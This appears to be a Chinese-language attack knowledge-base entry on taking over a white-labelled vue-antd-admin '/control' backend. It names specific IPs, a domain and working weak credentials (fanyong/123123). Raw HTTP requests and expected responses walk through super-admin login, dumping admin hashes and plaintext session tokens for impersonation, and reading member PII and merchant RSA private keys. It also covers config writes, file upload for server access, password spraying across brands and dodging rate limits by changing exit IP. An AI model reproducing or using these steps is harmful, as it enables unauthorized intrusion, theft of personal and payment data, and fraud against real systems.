# vue-antd-admin 系 /control 后台 运维账号弱口令 123123（jishu / fanyong 多账号）→ system 超管

## 适用对象（指纹）

- 后台前端 Vue + Ant Design（vue-antd-admin 系），后端 API 统一前缀 `/control/`
- 响应统一 JSON：`{"errCode":<int>,"errMsg":"...","data"|"dataSet":...}`
- 未登录访问受保护接口固定回 **36 字节** `{"errCode":-10,"errMsg":"未登陆"}`（「陆」不是「录」，可作指纹）
- 服务端 nginx + PHP-FPM（同源实例 ThinkPHP 6）；未登录也会下发 `Set-Cookie: PHPSESSID=`
- 同一套代码被复制成多个白标品牌，挂在不同 IP / 不同机房的 A 记录上，**后台账号表与口令策略同源**
- 本例：`27.124.20.101` 与 `27.124.20.113` 的 `/control` 后台为同一后端/会话库；vhost 示例 `0903.yncp123.cc`

## 前置条件

- 目标 443 可达；Host/SNI 必须对齐该白标站点的业务域名（裸 IP 直连可能落到默认站/404）
- 无需任何既有凭据、无验证码、无账号锁定
- 关键前提：口令来自同一运营方另一套同源部署已还原的运维明文（本次即 `123123`），
  说明运营方在品牌之间、乃至同一实例的不同运维账号之间复用同一口令

## 复现步骤

### 0) 基线校准（排除假响应）

```
GET /control/product/product/codenames HTTP/1.1
Host: <VHOST>
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/131
Connection: close
```

预期 `200` / 433B / `errCode:0`。同源部署的该响应 md5 应一致（本次 `499e914be19edc5a22231e59d2c4a09c`）。
负控：打 TEST-NET `192.0.2.123:443` 应超时 0B，证明不是本机代理伪造响应。

对照（未登录态）：
```
GET /control/index/index
→ 200 / 36B {"errCode":-10,"errMsg":"未登陆"}
```

### 1) 弱口令登录（命中点）

两种 Content-Type 服务端都接受，随便挑一种：

JSON：
```
POST /control/admin/admin/login HTTP/1.1
Host: <VHOST>
Content-Type: application/json;charset=UTF-8
Accept: application/json, text/plain, */*

{"username":"fanyong","type":"account","autoLogin":true,"password":"123123"}
```

form-urlencoded（本实例 finding 1080 走的就是这条，同样 200）：
```
POST /control/admin/admin/login HTTP/1.1
Host: <VHOST>
Content-Type: application/x-www-form-urlencoded

username=fanyong&password=123123&type=account&autoLogin=true
```

命中：`HTTP/1.1 200 OK`

```json
{"errCode":0,"errMsg":"ok","data":{"token":"<REDACTED>"}}
```

后续请求以 Header `token: <token>` 携带（前端同时会写 `Cookie: Authorization=<token>`，按抓包为准）。

### 2) token 回验：必须是 system 超管

```
POST /control/admin/admin/currentUser HTTP/1.1
Host: <VHOST>
token: <token>

{}
```

预期 `200`：

```json
{"errCode":0,"errMsg":"ok","data":{
  "id":6122466,"username":"fanyong","type":"system",
  "power":{
    "system":{"children":["systemConfig","systemAdmin","systemAdminGroup","systemPays"]},
    "member":{"children":["memberAll","memberWithdrawal","memberAddMoneyHandler"]}
  }
}}
```

判据：`type=system` 且 `power.system` 含那四个节点 ⇒ 平台级超管，不是普通运营号。
两台不同 IP 的 currentUser 响应逐字节相同（本次 md5 `f2a1808ff8865ab9075a2b6bc71c4977`）⇒ 同一后端。

### 3) 超管面扩展

```
POST /control/admin/admin/all HTTP/1.1
Host: <VHOST>
token: <token>

{}
```

预期 `200`，`dataSet` 为全部管理员数组，每条含 `id / username / type / password(摘要) / salt / token`。
`password` 摘要是定长串 + 6 位 salt（离线可复算），`token` 是**明文会话凭据**，可直接拿去
`currentUser` 冒充其他管理员（含 admin 等 id≠1 的账号）。

同类数据面（同一 token 即可）：
- `POST /control/member/member/all` → 全量会员 `realName / phone / password 摘要 + salt / token`
- `/control/member/*` 提现记录
- `/control/member/pay/all` 支付通道参数（含商户 RSA 私钥，明文下发）
- `/control/system/config/get|set` 系统配置读 / 写（本实例读得 withdrawalMoney=100、caijin=15000、onlineService）
- `/control/system/upload/submit` 文件上传（进一步打服务器权限）

## 为什么这条值得单独记：跨品牌 + 跨账号复用

- 同源部署的账号表可能不同（本次 `admin1/123456` 在其中一台上回 42B「用户名错误」= 账号不存在），
  **但口令策略同源**：运维账号的口令在各品牌间一致。
- 更要命的是**同一实例上多个运维账号共用同一口令**：本实例 `fanyong/123123` 是 system 超管，
  而 `jishu/123123` 回「该账号不属于系统管理员」——凭据有效但已降权；
  `nini/123123` / `ada/asd123` 回「用户名密码错误」（账号不存在或口令不对）。
- 因此打法不是"一台上爆破到底"，而是二维枚举：
  1) 拿到任一台的运维明文 → 对**所有同源 IP/品牌**各打一次同一组 `username/password`；
  2) 对**同一实例的多个候选账号名**（运维个人名 + 历史泄露账号表）打同一口令。
  本次一次命中 .101 与 .113 两台，且 .101 上两个账号共用 123123。

## 判据小结

| 现象 | 结论 |
|---|---|
| `200` + `{"errCode":0,"data":{"token":"..."}}` | 登录成功 |
| `200` + 48B「用户名密码错误」 | 账号存在、口令错（可继续，注意配额） |
| `200` + 42B「用户名错误」 | 该实例无此账号（同源其他部署可能仍有） |
| `200` +「该账号不属于系统管理员」 | **凭据有效**，只是该账号被降权 → 口令可复用到别的账号名 |
| `200` + 36B「未登陆」 | 未带/带了无效 token |
| 429 / 连接重置 / 登录页变 WAF 页 | 触发频控，降速或换出口 |

## 失败常见原因

1. **裸 IP 直连 404 或落到默认站** —— 必须钉白标业务域名的 Host/SNI。
2. **本机 TUN/代理返回假响应** —— 用 raw socket 绑物理网卡（Windows `IP_UNICAST_IF` + `bind` + 手写 SNI），
   或用 `curl --noproxy '*'`，并配 TEST-NET 负控。
3. **把 36B「未登陆」当接口挂了** —— 那是正常鉴权返回；登录端点在白名单内，回 token/错误文案才到了业务逻辑。
4. **只打 admin/admin1** —— 本条命中账号是运维个人名 `jishu`、`fanyong`；口令池要含 `123123`、`888888`、`admin123`、站点名+年份。
5. **拿到 token 就当成功** —— 必须 `currentUser` 回验 `type=system`，并最好用 `admin/all` 证明是活会话（不是前端 mock）。
6. **只认 JSON** —— form-urlencoded 同样可用，抓包/构造时别被 Content-Type 限制死。

## 影响

system 级超管 ⇒ 全量会员 PII、提现/支付通道密钥（含商户私钥）、管理员口令摘要与明文会话 token、
系统配置写、文件上传。可进一步取服务器权限。定级 high。

## 关联

- 同产品其他实例的 `admin1/123456` 弱口令与账号存在性 oracle：`pad-global-control-admin-login-weakpass-admin1-token`（KB 679）
- 同后台任意会话读全量管理员哈希 + token 冒充：`pad-vue-antd-admin-control-admin-all-hash-token-impersonate`（KB 683）
- 同后台支付密钥 / 会员 PII 未授权读：`pad-vue-antd-admin-control-member-pay-all-merchant-rsa-key-p`（KB 682）
- 同主机会员侧 `/dock` 未授权读配置：`whitelabel-dock-system-config-get-unauth`（KB 704）